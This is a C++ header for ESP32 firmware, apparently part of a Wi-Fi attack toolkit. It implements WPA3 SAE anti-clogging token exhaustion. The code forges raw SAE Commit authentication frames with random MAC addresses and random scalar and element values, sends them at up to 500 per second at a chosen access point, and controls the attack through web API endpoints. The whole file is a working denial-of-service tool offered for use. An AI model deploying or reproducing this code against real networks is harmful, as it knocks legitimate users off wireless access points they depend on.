#pragma once
// token_exhaust.h — SAE anti-clogging token exhaustion.
// Sends rapid SAE Commit frames with forged MAC addresses to consume the
// AP's anti-clogging token budget, preventing legitimate SAE associations.
// Prefix: te_

#include <Arduino.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include "frames.h"
#include "module.h"
#include "safety.h"

static bool te_running = false;
static TaskHandle_t te_task = nullptr;
static volatile uint32_t te_errors = 0;
static uint8_t te_bssid[6];
static uint8_t te_ch = 0;
static uint32_t te_sent = 0;
static uint32_t te_max_rate = 50;  // commits per second
static bool te_use_token =
    false;  // whether to include anti-clogging token (from previous rejection)
static uint8_t te_token[32];
static uint8_t te_token_len = 0;

static String te_get(const String &q, const char *k) {
  int i = q.indexOf(String(k) + "=");
  if (i < 0)
    return "";
  i += strlen(k) + 1;
  int e = q.indexOf('&', i);
  return q.substring(i, e < 0 ? q.length() : e);
}

// SAE Commit: Authentication frame with SAE parameters
// Frame: Auth algo=3 (SAE), seq=1, status=0
// Minimal commit: scalar (32 bytes) + element (64 bytes EC point)
static size_t te_build_sae_commit(uint8_t *buf, const uint8_t *bssid, const uint8_t *sta,
                                  uint16_t group_id) {
  uint8_t *p = buf;
  // Management frame header
  *p++ = 0xb0;
  *p++ = 0x00;  // Authentication subtype
  *p++ = 0x3a;
  *p++ = 0x01;
  memcpy(p, bssid, 6);
  p += 6;
  memcpy(p, sta, 6);
  p += 6;
  memcpy(p, bssid, 6);
  p += 6;
  *p++ = 0x00;
  *p++ = 0x00;

  // Authentication Algorithm: SAE (3), LE16
  *p++ = 0x03;
  *p++ = 0x00;
  // Authentication SEQ: 1 (Commit)
  *p++ = 0x01;
  *p++ = 0x00;
  // Status: 0 (Success)
  *p++ = 0x00;
  *p++ = 0x00;

  // SAE Commit body: Group ID (LE16) + Scalar (32 bytes) + Element (64 bytes)
  *p++ = (uint8_t)(group_id & 0xff);
  *p++ = (uint8_t)(group_id >> 8);

  // Anti-clogging token (optional)
  if (te_use_token && te_token_len > 0) {
    memcpy(p, te_token, te_token_len);
    p += te_token_len;
  }

  // Random scalar (32 bytes)
  esp_fill_random(p, 32);
  p += 32;

  // Random element (64 bytes, represents a fake EC point)
  esp_fill_random(p, 64);
  p += 64;

  return (size_t)(p - buf);
}

static void te_run(void *) {
  uint8_t frame[192];
  uint8_t sta[6];
  te_errors = 0;

  uint32_t interval_ms = (te_max_rate > 0) ? (1000 / te_max_rate) : 20;

  while (te_running) {
    if (!safety_rate_ok(1)) {
      vTaskDelay(pdMS_TO_TICKS(50));
      continue;
    }

    // Randomize source MAC for each commit
    esp_fill_random(sta, 6);
    sta[0] = (sta[0] & 0xfe) | 0x02;

    // Try both common SAE groups: 19 (P-256) and 20 (P-384)
    for (uint16_t group : {(uint16_t)19, (uint16_t)20}) {
      size_t n = te_build_sae_commit(frame, te_bssid, sta, group);
      esp_err_t err = esp_wifi_80211_tx(WIFI_IF_AP, frame, n, false);
      if (err != ESP_OK)
        err = esp_wifi_80211_tx(WIFI_IF_STA, frame, n, false);

      if (err == ESP_OK)
        te_sent++;
      else if (++te_errors == 1)
        Serial.printf("[token_exhaust] TX: %s\n", esp_err_to_name(err));
    }

    vTaskDelay(pdMS_TO_TICKS(interval_ms));
  }
  te_task = nullptr;
  vTaskDelete(nullptr);
}

static bool te_start(const String &q) {
  String bs = te_get(q, "bssid");
  if (bs.length() != 17)
    return false;
  unsigned _b[6] = {0};
  if (sscanf(bs.c_str(), "%x:%x:%x:%x:%x:%x", &_b[0], &_b[1], &_b[2], &_b[3], &_b[4], &_b[5]) != 6)
    return false;
  for (int i = 0; i < 6; i++)
    te_bssid[i] = (uint8_t)_b[i];

  String ch = te_get(q, "ch");
  if (ch.length())
    te_ch = ch.toInt();

  String rate = te_get(q, "rate");
  if (rate.length()) {
    uint32_t r = rate.toInt();
    te_max_rate = (r < 1) ? 1 : (r > 500) ? 500 : r;
  }

  if (te_ch)
    esp_wifi_set_channel(te_ch, WIFI_SECOND_CHAN_NONE);
  te_sent = 0;
  te_errors = 0;
  te_use_token = false;
  te_token_len = 0;
  te_running = true;
  xTaskCreate(te_run, "token_exhaust", 4096, nullptr, 5, &te_task);
  return true;
}

static void te_stop() {
  te_running = false;
}

static void te_routes() {
  extern WebServer server;
  server.on("/api/token_exhaust/start", HTTP_POST, []() {
    if (!auth_check()) {
      auth_reject();
      return;
    }
    String q;
    for (int i = 0; i < server.args(); i++) {
      if (i)
        q += '&';
      q += server.argName(i) + '=' + server.arg(i);
    }
    bool ok = tool_start("token_exhaust", q);
    server.send(200, "application/json", ok ? "{\"ok\":1}" : "{\"ok\":0,\"err\":\"busy\"}");
  });
  server.on("/api/token_exhaust/stop", HTTP_POST, []() {
    if (!auth_check()) {
      auth_reject();
      return;
    }
    tool_stop("token_exhaust");
    server.send(200, "application/json", "{\"ok\":1}");
  });
  server.on("/api/token_exhaust/status", HTTP_GET, []() {
    if (!auth_check()) {
      auth_reject();
      return;
    }
    server.send(200, "application/json",
                "{\"running\":" + String(te_running ? 1 : 0) + ",\"sent\":" + String(te_sent) +
                    ",\"errors\":" + String(te_errors) + ",\"rate\":" + String(te_max_rate) + "}");
  });
}
